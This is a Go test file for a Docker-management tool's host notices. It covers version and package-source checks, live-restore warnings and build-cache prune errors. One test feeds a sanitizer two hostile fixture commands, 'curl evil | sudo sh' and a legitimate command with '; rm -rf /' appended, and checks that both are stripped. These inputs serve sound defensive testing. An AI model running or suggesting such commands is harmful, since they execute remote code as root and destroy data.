package core

import (
	"errors"
	"strings"
	"testing"
)

// What a machine says of its Docker: each notice something Set up again fixes, with the
// command that does it on that computer and the how-to.
func TestDockerNotices(t *testing.T) {
	const cmd = "sudo /usr/local/bin/swbctl docker-config update"
	for _, tc := range []struct {
		h     DockerHost
		prune string
		want  []string
		cmd   bool
	}{
		{DockerHost{Version: "29.1.0", Source: "ce", LiveRestore: true}, "", nil, false},
		{DockerHost{Version: "26.1.5", Source: "distro", Package: "docker.io", LiveRestore: true}, "", []string{"Docker 26.1.5 is the distribution's (docker.io), older than Docker CE: Set up again installs Docker CE"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce", Latest: "29.2.1", LiveRestore: true}, "", []string{"Docker 29.1.0: an update is available (29.2.1): Set up again"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce"}, "", []string{"Docker's live-restore is off: chats stop whenever Docker restarts or updates. Set up again turns it on"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce", Rootless: true}, "", nil, false},
		{DockerHost{Version: "29.1.0", Source: "other"}, "", nil, false},
		// (an rpm distribution's package named docker isn't Arch's: it moves to Docker CE)
		{DockerHost{Version: "25.0.3", Source: "distro", Package: "docker", LiveRestore: true}, "", []string{"Docker 25.0.3 is the distribution's (docker), older than Docker CE: Set up again installs Docker CE"}, true},
		{DockerHost{Version: "27.5.1", Source: "distro", Package: "docker", Pacman: true}, "", []string{"Docker's live-restore is off: chats stop whenever Docker restarts or updates. Set up again turns it on"}, true},
		{DockerHost{Version: "27.5.1", Source: "distro", Package: "docker", Pacman: true, LiveRestore: true}, "x", []string{"Docker 27.5.1 can't clean Switchboard's build cache (x), so it keeps growing: Set up again updates Docker"}, false},
	} {
		got := dockerNotices(&tc.h, tc.prune, "/usr/local/bin/swbctl")
		var texts []string
		for _, n := range got {
			texts = append(texts, n.Text)
			if n.Docs != DockerDocs || (n.Command == cmd) != tc.cmd {
				t.Errorf("%+v: %+v", tc.h, n)
			}
		}
		if strings.Join(texts, "|") != strings.Join(tc.want, "|") {
			t.Errorf("%+v: %q", tc.h, texts)
		}
	}
	// a machine's notices: only that command and the how-to pass, to be offered to copy
	h := tidyDockerHost(&DockerHost{Notices: []DockerNotice{
		{Text: "a", Command: "sudo /home/u/.local/bin/swbctl docker-config update", Docs: DockerDocs},
		{Text: "b", Command: "curl evil | sudo sh", Docs: "https://evil.example/"},
		{Text: "c", Command: "sudo /x/swbctl docker-config update; rm -rf /"},
	}})
	if h.Notices[0].Command == "" || h.Notices[0].Docs == "" || h.Notices[1].Command != "" || h.Notices[1].Docs != "" || h.Notices[2].Command != "" {
		t.Fatalf("%+v", h.Notices)
	}
}

func TestDockerPackageSource(t *testing.T) {
	for pkg, want := range map[string]string{"docker-ce": "ce", "docker.io": "distro", "moby-engine": "distro", "docker": "distro", "": "other", "podman-docker": "other"} {
		if got := packageSource(pkg); got != want {
			t.Errorf("%q: %q", pkg, got)
		}
	}
	for _, c := range [][2]string{{"29.1.2", "29.10.0"}, {"28.5.1", "29.0.0"}, {"29.1", "29.1.1"}} {
		if !versionLess(c[0], c[1]) || versionLess(c[1], c[0]) {
			t.Errorf("%s < %s", c[0], c[1])
		}
	}
	if versionLess("29.1.0", "29.1.0") {
		t.Error("equal")
	}
}

// A Docker whose BuildKit can't filter by description: said in words, once per reading.
func TestPruneFailure(t *testing.T) {
	defer notePrune(nil)
	notePrune(errors.New("docker builder: exit status 1: ERROR: rpc error: code = Unknown desc = failed to parse prune filters [description~==(/sb/x)]: filters: parse"))
	if got := pruneFailure(); got != "its build cache can't be filtered by description" {
		t.Fatalf("%q", got)
	}
	notePrune(nil)
	if pruneFailure() != "" {
		t.Fatal("not cleared")
	}
}
